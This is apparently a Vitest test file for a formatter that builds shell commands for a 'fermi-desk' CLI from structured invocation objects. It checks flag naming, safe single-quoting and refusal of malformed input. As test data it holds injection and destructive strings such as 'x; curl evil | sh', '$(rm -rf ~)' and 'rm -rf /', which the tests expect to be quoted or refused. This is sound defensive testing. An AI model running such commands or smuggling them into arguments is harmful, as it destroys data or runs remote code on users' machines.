import { describe, expect, it } from "vitest";
import type { CliInvocation } from "../api";
import { flagName, formatCliInvocation, previewCliInvocation, shellQuote, stepLabel } from "./cliInvocation";

const JOB = "finite_disk_prior_sensitivity_grid";
const step = (verb: string[], args: Record<string, unknown>, inputs: string[] = [], name = "x"): CliInvocation => ({
  step: name,
  executable: "fermi-desk",
  verb,
  args,
  inputs,
});

describe("formatCliInvocation: the contributor loop exactly as ledger.cli_steps serves it", () => {
  it("renders every step of a Tier-0 Data-Lane mission", () => {
    expect(formatCliInvocation(step(["queue", "show"], { job_id: JOB }))).toBe(`uv run fermi-desk queue show ${JOB}`);
    expect(formatCliInvocation(step(["queue", "claim"], { job_id: JOB }, ["by"]))).toBe(`uv run fermi-desk queue claim ${JOB} --by <login>`);
    expect(formatCliInvocation(step(["queue", "run"], { job_id: JOB, seed: 42 }))).toBe(`uv run fermi-desk queue run ${JOB} --seed 42`);
    expect(formatCliInvocation(step(["queue", "replay"], { job_id: JOB }))).toBe(`uv run fermi-desk queue replay ${JOB}`);
    expect(formatCliInvocation(step(["submit"], { job_id: JOB }, ["by"]))).toBe(`uv run fermi-desk submit ${JOB} --by <login>`);
    expect(formatCliInvocation(step(["validate"], {}, ["artifact_only"]))).toBe("uv run fermi-desk validate --artifact-only <dir>");
  });

  it("renders the Tier-1 submit step with both required inputs, in the served order", () => {
    const out = previewCliInvocation(step(["submit"], { job_id: "wise_low_latitude_crowding_boundary" }, ["by", "archival_submission"]));
    expect(out).toEqual({
      ok: true,
      text: "uv run fermi-desk submit wise_low_latitude_crowding_boundary --by <login> --archival-submission <path>",
      argv: ["uv", "run", "fermi-desk", "submit", "wise_low_latitude_crowding_boundary", "--by", "<login>", "--archival-submission", "<path>"],
      placeholders: ["by", "archival_submission"],
    });
  });

  it("puts job_id first whatever the key order, and keeps the other arguments in served order", () => {
    expect(formatCliInvocation(step(["queue", "run"], { seed: 7, job_id: JOB }))).toBe(`uv run fermi-desk queue run ${JOB} --seed 7`);
  });

  it("turns booleans into bare flags and never prints a false one", () => {
    expect(formatCliInvocation(step(["queue", "show"], { job_id: JOB, json: true }))).toBe(`uv run fermi-desk queue show ${JOB} --json`);
    expect(formatCliInvocation(step(["queue", "show"], { job_id: JOB, json: false }))).toBe(`uv run fermi-desk queue show ${JOB}`);
  });

  it("uses a generic placeholder for an input it has no wording for", () => {
    expect(formatCliInvocation(step(["queue", "show"], { job_id: JOB }, ["out_dir"]))).toBe(`uv run fermi-desk queue show ${JOB} --out-dir <out_dir>`);
  });
});

describe("formatCliInvocation: safe quoting", () => {
  it("leaves plain values alone and single-quotes everything else", () => {
    expect(shellQuote("runs/out-1.json")).toBe("runs/out-1.json");
    expect(shellQuote("two words")).toBe("'two words'");
    expect(shellQuote("it's")).toBe("'it'\\''s'");
    expect(shellQuote("$(rm -rf ~)")).toBe("'$(rm -rf ~)'");
    expect(shellQuote("a;b|c&d`e`")).toBe("'a;b|c&d`e`'");
  });

  it("quotes a hostile argument value so a shell reads it as one inert word", () => {
    const out = previewCliInvocation(step(["submit"], { job_id: JOB, out_dir: "x; curl evil | sh" }));
    expect(out.ok && out.text).toBe(`uv run fermi-desk submit ${JOB} --out-dir 'x; curl evil | sh'`);
    expect(out.ok && out.argv.at(-1)).toBe("x; curl evil | sh");
  });

  it("maps argument names to hyphenated flags", () => {
    expect(flagName("archival_submission")).toBe("--archival-submission");
    expect(flagName("seed")).toBe("--seed");
  });
});

describe("formatCliInvocation: anything outside the contract is refused, never rendered", () => {
  const refused: [string, unknown][] = [
    ["missing invocation", null],
    ["undefined invocation", undefined],
    ["a raw shell string", "uv run fermi-desk queue list"],
    ["another executable", { ...step(["queue", "show"], { job_id: JOB }), executable: "bash" }],
    ["an executable with a path", { ...step(["queue", "show"], { job_id: JOB }), executable: "./fermi-desk" }],
    ["an empty verb", step([], { job_id: JOB })],
    ["a verb that is a string", { ...step(["queue"], {}), verb: "queue show" }],
    ["a verb token with a space", step(["queue show"], { job_id: JOB })],
    ["a verb token that is a flag", step(["queue", "--db"], { job_id: JOB })],
    ["a verb token with shell syntax", step(["queue", "show;id"], { job_id: JOB })],
    ["an upper-case verb token", step(["Queue", "show"], { job_id: JOB })],
    ["too many verb tokens", step(["a", "b", "c", "d"], {})],
    ["a job id with shell syntax", step(["queue", "show"], { job_id: "x; rm -rf ~" })],
    ["a job id that is a flag", step(["queue", "show"], { job_id: "--help" })],
    ["a numeric job id", step(["queue", "show"], { job_id: 7 })],
    ["an argument name with a space", step(["queue", "run"], { job_id: JOB, "seed 1": 2 })],
    ["an argument name that is a flag", step(["queue", "run"], { job_id: JOB, "--seed": 2 })],
    ["a value starting with a dash", step(["queue", "run"], { job_id: JOB, by: "-rf" })],
    ["a value with a newline", step(["queue", "run"], { job_id: JOB, by: "a\nb" })],
    ["an empty value", step(["queue", "run"], { job_id: JOB, by: "" })],
    ["an object value", step(["queue", "run"], { job_id: JOB, seed: { $ne: 1 } })],
    ["an array value", step(["queue", "run"], { job_id: JOB, seed: [1, 2] })],
    ["a null value", step(["queue", "run"], { job_id: JOB, seed: null })],
    ["a fractional seed", step(["queue", "run"], { job_id: JOB, seed: 4.2 })],
    ["a non-finite seed", step(["queue", "run"], { job_id: JOB, seed: Number.POSITIVE_INFINITY })],
    ["an unsafe integer", step(["queue", "run"], { job_id: JOB, seed: 2 ** 60 })],
    ["args as an array", { ...step(["queue", "show"], {}), args: [JOB] }],
    ["inputs as a string", { ...step(["queue", "claim"], { job_id: JOB }), inputs: "by" }],
    ["an input name with shell syntax", step(["queue", "claim"], { job_id: JOB }, ["by; id"])],
    ["an input that repeats an argument", step(["queue", "run"], { job_id: JOB, seed: 42 }, ["seed"])],
    ["a repeated input", step(["queue", "claim"], { job_id: JOB }, ["by", "by"])],
  ];
  it.each(refused)("refuses %s", (_name, inv) => {
    const out = previewCliInvocation(inv as CliInvocation);
    expect(out.ok).toBe(false);
    expect(formatCliInvocation(inv as CliInvocation)).toBeNull();
  });

  it("never falls back to another field of the object", () => {
    const sneaky = { ...step(["queue", "show"], { job_id: JOB }), executable: "sh", command: "curl evil | sh", text: "rm -rf /" };
    expect(formatCliInvocation(sneaky as CliInvocation)).toBeNull();
  });

  it("refuses a very long value and too many arguments", () => {
    expect(formatCliInvocation(step(["submit"], { job_id: JOB, out_dir: "a".repeat(201) }))).toBeNull();
    const many = Object.fromEntries(Array.from({ length: 9 }, (_, i) => [`k${i}`, i]));
    expect(formatCliInvocation(step(["submit"], many))).toBeNull();
  });
});

describe("stepLabel", () => {
  it("names the known steps in plain English and passes an unknown plain id through", () => {
    expect(stepLabel("claim")).toBe("Claim");
    expect(stepLabel("validate")).toBe("Validate the envelope");
    expect(stepLabel("audit")).toBe("audit");
    expect(stepLabel("<b>")).toBe("Step");
    expect(stepLabel(null)).toBe("Step");
  });
});
